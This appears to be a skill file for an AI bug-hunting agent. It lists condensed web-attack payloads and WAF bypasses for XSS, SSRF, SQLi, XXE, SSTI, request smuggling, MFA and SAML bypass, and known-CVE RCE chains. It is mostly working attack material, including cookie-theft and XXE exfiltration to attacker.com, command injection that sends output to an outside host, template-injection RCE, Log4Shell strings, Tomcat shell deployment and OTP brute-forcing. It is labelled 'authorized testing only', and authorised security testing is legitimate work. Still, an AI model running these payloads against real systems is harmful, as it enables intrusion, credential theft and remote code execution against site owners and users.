---
name: security-arsenal
description: Use for XSS/SSRF/SQLi/XXE/SSTI payloads or WAF bypasses.
---
# SECURITY ARSENAL (condensed) — authorized testing only.
## XSS
Probes: <script>alert(document.domain)</script>, <img src=x onerror=alert(1)>, <svg onload=alert(1)>, "><script>alert(1)</script>, javascript:alert(1). Cookie theft: <img src=x onerror="fetch('https://attacker.com?c='+document.cookie)"> (btoa variant).
CSP: unsafe-inline blocked→fetch exfil; nonce→reflect it; Angular {{constructor.constructor('alert(1)')()}}; React dangerouslySetInnerHTML; Vue v-html; mXSS <noscript><p title="</noscript><img src=x onerror=alert(1)>">; polyglot '><marquee><img src=x onerror=confirm(1)></marquee><plaintext/onmouseover=prompt(1)>.
DOM sources: location.hash/search/href, referrer, window.name, document.URL. Sinks: innerHTML, outerHTML, document.write, eval, setTimeout/setInterval(string), new Function, element.src/href, location.href.
## SSRF
AWS 169.254.169.254/latest/meta-data/(+iam/security-credentials/ROLE, user-data); GCP metadata.google.internal/computeMetadata/v1/.../token+Metadata-Flavor: Google; Azure /metadata/instance+Metadata: true. Internal: 6379 Redis, 9200 ES, 27017 Mongo, 2375 Docker (RCE), 8080, K8s 10.96.0.1:443.
IP bypass→127.0.0.1: 2130706433 dec, 0177.0.0.1 oct, 0x7f.0x0.0x0.0x1, 127.1, [::1], [::ffff:127.0.0.1], [::ffff:0x7f000001], full-width 127。0。0。1, ①②⑦.⓪.⓪.①, DNS rebinding, redirect chain allowed.com/redirect?to=169.254.169.254, parser confusion http://user@attacker.com, CNAME-to-internal, gopher://127.0.0.1:6379/_INFO.
## SQLi
Detect: ' '' ') ' OR '1'='1 ' OR 1=1-- '; SELECT 1/0--. Blind: MySQL SLEEP(5), PG pg_sleep(5), MSSQL WAITFOR DELAY, Oracle dbms_pipe.receive_message('a',5).
Union: ' ORDER BY N--→cols; 0' UNION SELECT NULL,'MARKER',NULL--; fingerprint @@version/version()/SYSTEM_USER; INFORMATION_SCHEMA.TABLES (Oracle ALL_TABLES); dump GROUP_CONCAT/STRING_AGG/LISTAGG. One readable sensitive value = valid finding; DB→OS only if sysadmin+in scope.
WAF: /*!50000 SELECT*/, SE/**/LECT, SeLeCt, %27, ʼ, OR→||, =→LIKE, space→%0a/%0b/+//**/. Stack→DBMS: .asp→MSSQL, .php→MySQL, Java→PG/MSSQL/Oracle, Python/Rails→PG/MySQL.
sqlmap tampers: ModSec modsecurityversioned,modsecurityzeroversioned,space2comment,randomcase; Cloudflare space2comment,randomcase,charencode,between; AWS between,charencode,chardoubleencode; Imperva randomcase,space2comment,equaltolike; MySQL +bluecoat,charunicodeencode,greatest,halfversionedmorekeywords,versionedkeywords; MSSQL +charunicodeencode,space2dash,space2mssqlblank; unknown +apostrophemask,base64encode,chardoubleencode,multiplespaces,nonrecursivereplacement,percentage,space2plus,unionalltounion,unmagicquotes; also commalesslimit,lowercase,uppercase,space2hash/mysqlblank/plus/randomblank,symboliclogical,xforwardedfor. --random-agent --delay=2 --level=5 --risk=3.
## XXE
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>; blind HTTP entity→collaborator; blind exfil: %data param entity from file:// wrapped into http://attacker.com/?%data;. Upload: SVG <image href="file:///etc/passwd"/>, DOCX word/document.xml.
## Path traversal
../../../etc/passwd, ....//, ..%2F..%2F, %2e%2e%2f, ..%252f, %00.jpg, ....\, %c0%ae%c0%ae%c0%af, 。。/, web.xml%3f, php://filter/..., prefix-anchor break.
## IDOR / auth bypass
Swap numeric/UUID; method swap PUT↔DELETE; /v1 rollback; ?user_id=456; batch ids=1,2,3; nested parent; X-User-ID header. Vertical: {"role":"admin"}, {"isAdmin":true}, {"admin":1}; hidden fields; GraphQL { __schema { types { name fields { name } } } }.
## JWT / OAuth / redirect
JWT none-alg ({"alg":"none","typ":"JWT"}, empty sig); hashcat -a 0 -m 16500 jwt.txt rockyou.txt; RS256→HS256 sign w/ public key. OAuth: no code_challenge & 302 = PKCE not enforced; missing/static state = CSRF. Redirect bypasses: @-trick, //evil.com, ///evil.com, backslash, %252f, %09, #target.com, %00, param pollution last-wins, ..%2F..%2F, subdomain abuse, IDN homoglyph, data:text/html,. CBC blob + 1-byte flip→500 = padding oracle (see web2-vuln-classes PadBuster).
## NoSQLi (Mongo)
{"u":{"$ne":null},"p":{"$ne":null}}, {"$regex":".*"}, {"$gt":""}, {"$where":"this.username=='admin'"}, {"$in":["admin","root"]}; GET ?username[$ne]=null&password[$ne]=null (%5B%24ne%5D).
## Command injection
; id | id id $(id) && id || id ; sleep 5. OOB: ; curl/nslookup attacker.burpcollaborator.net, wget https://attacker.com/$(id|base64). Space: {cat,/etc/passwd}, ${IFS}; keyword: c'a't, $(printf '\x63\x61\x74'), $BASH -c 'id'. Windows: & dir, type C:\Windows\win.ini. Filenames: test.jpg; id, test$(id).jpg.
## SSTI
Probe: {{7*7}} Jinja2/Twig; ${7*7} Freemarker/Spring; <%= 7*7 %> ERB/EJS; #{7*7} Mako/Pebble; *{7*7} Thymeleaf; {{7*'7'}}→7777777 Jinja2.
RCE: Jinja2 {{config.__class__.__init__.__globals__['os'].popen('id').read()}} + mro-subclasses variant; Twig {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}, {{['id']|filter('system')}}; Freemarker ${"freemarker.template.utility.Execute"?new()("id")}; ERB system("id"), IO.popen('id').read; Thymeleaf ${T(java.lang.Runtime).getRuntime().exec('id')}, __${...}__::.x; EJS process.mainModule.require('child_process').execSync('id'). Test: bio fields, email/invoice/PDF templates, errors, search reflections.
## HTTP smuggling
CL.TE: CL:13+TE:chunked, body 0\n\nSMUGGLED. TE.CL: TE first, CL:3, 8\nSMUGGLED\n0\n\n. TE.TE: xchunked, dup TE, tab/space prefix, folded header. H2.CL: manual Content-Length. Detect: Burp HTTP Request Smuggler; ~10s timeout=confirmed. Impact: capture victim request/token→admin; +cache poisoning→stored XSS at scale.
## WAF bypass
Soft block=200+block page (cf-challenge, F5 Support ID, _Incapsula_Resource). 401=past WAF; 500=backend exception; 502/503=reached origin. Confirmed: OK status, no vendor sig, >5% off block baseline. Log IDs: CF-Ray, F5 Support ID, ModSec [id "942100"], Imperva incident, X-Amzn-Trace-Id.
403 headers: XFF/True-Client-IP/CF-Connecting-IP/X-Originating-IP/X-ProxyUser-Ip/Client-IP/Forwarded/X-Remote-Addr/Via=127.0.0.1; X-Original-URL/X-Rewrite-URL/X-Forwarded-Host: /admin/localhost; X-HTTP-Method-Override: GET; verb swap. Paths: /admin/%2e/ %252e %c0%2e /admin;/ /admin/..;/ /admin/. // %20/%09/%0a /admin.json.
Fingerprints: cf-ray/__cf_bm, x-amzn-trace-id, akamai-x-*, incap_ses_*, TS cookie, barra_counter_session, X-Sucuri-ID, Wordfence, ModSec body.
Vendor: Cloudflare→TE+XFH or origin IP (crt.sh, Shodan ssl.cert.subject.cn, viewdns iphistory, curl --resolve); AWS→/**/ + >8KB body; Imperva→overlong + param pollution first-vs-last; F5→//admin; ModSec→encoding stacking; Akamai→Pragma: akamai-x-cache-on.
Encoding: '→%27→%2527→%25252527; &#39;/&#x27;; base64 <svg onload=eval(atob('YWxlcnQoMSk='))>.
Content-Type: dual CT, JSON as text/plain, charset=utf-16le part, boundary=x; BOUNDARY=y. Multipart: boundary simplify, null byte in boundary, x=filename="shell.aspx", post-terminator part, per-part image/jpeg, dup filename=, CRLF/LF mix. Tools: bughunter/tools/multipart_mutator.py, waf_encoder.py "<p>" --class sqli|xss|generic.
Junk: <script>+-+-1-+-+alert(1)+-+-</script>. NFKD full-width ＜img src⁼p onerror⁼＇prompt⁽1⁾＇﹥, Persian pr۰mpt(). IBM037: charset=ibm037 EBCDIC body — WAF blind, IIS decodes. JSON/XML: omit CT; null byte {"f"\x00: "p"}; XML ]X> tail; UTF-16 whole payload. Hop-by-hop: Connection: X-Forwarded-For, Keep-Alive strips XFF (also Authorization, Cookie, XFF, X-Real-IP often strippable).
NGINX/backend: Node \xA0/\x09; Flask \x85,\xA0,\x0B; Spring ;; PHP-FPM /admin.php/index.php; ModSec /foo%3f, /backup%2ebak; Spring suffix /admin.json.
Rate limit: /api/v1/Login, slash, %20, ?x=1, #, email %00/+alias; HTTP/2 multiplex (Turbo Intruder), WebSocket flood, GraphQL aliasing 100 logins/request, gRPC streaming; window-reset burst; ffuf -rate 1 -p 5.
Tools: ffuf -ac -rate -p -t -fc/-fs/-fw/-fr, header rotation, -mc 200 IP fuzz; wfuzz; nuclei -rate-limit 10; Burp: nowafpls, WAF Bypadd, HTTP Smuggler, Hackvertor, Param Miner, IP Rotate, Chunked Coding Converter, SAMLRaider. Flow: /bypass-403 <url> (38 probes)→fingerprint→waf_encoder→multipart_mutator→5min then kill.
## WebSocket
IDOR: subscribe other channel, get_history/getProfile w/ victim ID, admin.listUsers/getToken. CSWSH: attacker page opens WS, onmessage→fetch attacker; wscat -c ... -H "Origin: evil.com"/null/target.com.evil.com. Injection: XSS img, SQLi ' OR 1=1--, SSRF preview metadata.
## MFA bypass (7)
1 OTP brute ffuf -d '{"otp":"FUZZ"}' -w <(seq -w 000000 999999) -fc 400,429 -t 5; 2 OTP reuse; 3 response manipulation success:false→true, 401→200; 4 TOTP ±30s offset; 5 backup-code brute; 6 skip /mfa with pre-MFA cookie; 7 race two verifies (asyncio.gather).
## SAML
XSW: inject evil assertion (admin NameID) before signed legit. Comment injection admin<!---->@company.com. Sig stripping: decode, drop Signature, change NameID, re-encode. XXE in assertion. NameID: admin@, ${7*7} SSTI. SAMLRaider; base64 -d | xmllint --format. Triage: XSW/stripping Crit, comment High, XXE High, NameID Med/High.
## GF patterns
cat urls.txt | gf xss|ssrf|idor|sqli|redirect|lfi|rce|ssti|debug_logic|secrets|upload-fields|cors
## ALWAYS REJECTED
Missing CSP/HSTS/XFO; SPF/DKIM/DMARC missing; introspection alone; banner w/o CVE; non-sensitive clickjacking; tabnabbing; CSV injection; CORS wildcard w/o cred exfil; logout CSRF; self-XSS; open redirect alone; OAuth client_secret mobile; SSRF DNS-only; host header alone; non-critical rate limit; logout session persistence; concurrent sessions; internal IP disclosure; mixed content; weak ciphers; cookie flags alone; broken links; pre-ATO; autocomplete.
## CONDITIONALLY VALID — CHAIN FIRST
Redirect+OAuth theft=ATO Crit; clickjacking+sensitive PoC=Med; CORS+cred exfil=High; CSRF+sensitive=High; rate limit+OTP brute=Med/High; SSRF DNS+internal=Med; host header+reset poisoning=High; prompt injection+IDOR/exfil/RCE=High; S3+JS secrets=Med/High; self-XSS+CSRF=Med; takeover+redirect_uri=Crit; introspection+authbypass=High.
## Wordlists
~/wordlists: common.txt params.txt api-endpoints.txt dirs.txt sensitive.txt. Fuzz /.env /.git/config /config.json /credentials.json /backup.sql /.DS_Store /.well-known/security.txt; /admin /wp-admin /manager /console; /api/v1 /v2 /graphql /graphiql /swagger-ui.html /openapi.json.
## FRAMEWORK 1-DAY QUICK-WINS
Version+working PoC required (secret/reflected output/shell); banner alone=N/A. Fingerprint: headers, error pages, /META-INF/MANIFEST.MF, *.js.map.
- Spring Boot Actuator: probe env/heapdump/mappings/gateway on /actuator and /; heapdump→strings heap.hprof|grep -iE 'password|secret|aws_|jdbc:|bearer '; /env POST spring.cloud.bootstrap.location=http://ATTACKER/x.yml+/refresh→RCE. N/A: /health alone, masked /env.
- SpEL: #{7*7}→49=true sink (T() works); ${7*7}=placeholder trap, T() fails. #{T(java.lang.Runtime).getRuntime().exec('id')}; DNS #{T(java.net.InetAddress).getByName('X.oast.site')}.
- SCG CVE-2022-22947: POST /actuator/gateway/routes/poc with AddResponseHeader filter containing SpEL→/refresh→read Result header→delete. Unauth RCE.
- Log4Shell CVE-2021-44228: ${jndi:ldap://${hostName}.OAST.oast.site/a} in UA/X-Api-Version/Referer; variants ${${::-j}ndi:...}, ${lower:j}, ${jndi:dns://...}. OAST hit submittable; DNS-only=Med, LDAP RCE=Crit.
- Fastjson: {"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://OAST/a","autoCommit":true}→JNDIExploit gadget; autoType is not support=blocked. Jackson: polymorphic @class/enableDefaultTyping.
- ThinkPHP: ?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id; 5.1 ?s=index/\think\Request/input&filter[]=system&data=id.
- Werkzeug /console: PIN regen via LFI (username, flask.app, Flask, app.py path, MAC /sys/class/net/eth0/address, machine-id)→PIN algo→REPL RCE. Traceback alone=reportable info-leak.
- Tomcat: creds tomcat:tomcat/admin:admin/tomcat:s3cret on /manager/text/list; -T shell.war /manager/text/deploy?path=/poc; PUT /poc.jsp/ CVE-2017-12615.
- Struts S2-045: OGNL in Content-Type header→reflected output (403 often WAF virtual-patch).
- OFBiz CVE-2023-49070/2024-45195: /webtools/control/ViewBlogArticle?USERNAME=&PASSWORD=&requirePasswordChange=Y→Groovy/ProgramExport chain (jakabakos PoC); xmlrpc check. ≥18.12.16 patched.
- Confluence CVE-2022-26134: URL-encoded OGNL ${(#a=@IOUtils@toString(@Runtime@exec("id")...setHeader("X-Cmd-Response",#a))}→header output=unauth RCE. Check scope.
Chain: heapdump→AWS keys→cloud; shell→internal→SSRF/IDOR adjacent.
---
> Attribution: sumber awarexone/Agentic-Bug-Hunter @ skills/security-arsenal, lisensi MIT (authorized testing only).
